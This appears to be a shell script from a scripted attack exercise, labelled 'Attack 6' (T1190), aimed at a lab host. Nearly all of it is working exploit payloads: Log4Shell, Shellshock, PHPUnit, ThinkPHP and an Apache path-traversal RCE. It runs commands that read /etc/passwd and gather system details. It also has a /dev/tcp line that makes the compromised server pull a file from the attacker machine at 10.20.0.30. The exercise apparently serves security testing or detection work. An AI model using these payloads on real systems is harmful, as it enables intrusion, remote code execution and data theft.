# Attack 6: Attack on known weaknesses (T1190)
# Tries five weaknesses that attackers really use, each with its CVE number. The website has none of
# them. But somebody forgot an old Apache from 2021 on port 8080, and there, one of them works.
# In the end, it uses this weakness once more. This time, the answer shows nothing: the server
# fetches a file from this computer instead, as it would do with a program.
echo "nothing to do" > /tmp/orders.txt
python3 -m http.server 8001 --directory /tmp > /dev/null 2>&1 &
set -x
try="curl -s -g -o /dev/null -w %{http_code}\n --max-time 5 --path-as-is"
$try http://server/ -H 'X-Api-Version: ${jndi:ldap://10.20.0.30:1389/a}'                          # CVE-2021-44228, Log4Shell
$try http://server/cgi-bin/status -A '() { :; }; /bin/cat /etc/passwd'                            # CVE-2014-6271, Shellshock
$try http://server/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php -d '<?php echo md5(1);'     # CVE-2017-9841, PHPUnit
$try 'http://server/?s=/index/\think\app/invokefunction&function=system&vars[0]=id'               # CVE-2018-20062, ThinkPHP
$try 'http://server/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'echo; id'                             # CVE-2021-41773, Apache
sleep 2
curl -s --path-as-is 'http://server:8080/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'echo; id; uname -a; head -3 /etc/passwd'
sleep 2
fetch='exec 3<>/dev/tcp/10.20.0.30/8001; printf "GET /orders.txt HTTP/1.0\r\n\r\n" >&3; cat <&3 >/tmp/orders.txt'
$try 'http://server:8080/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/bash' -d "echo; $fetch"
{ set +x; } 2> /dev/null
kill %1
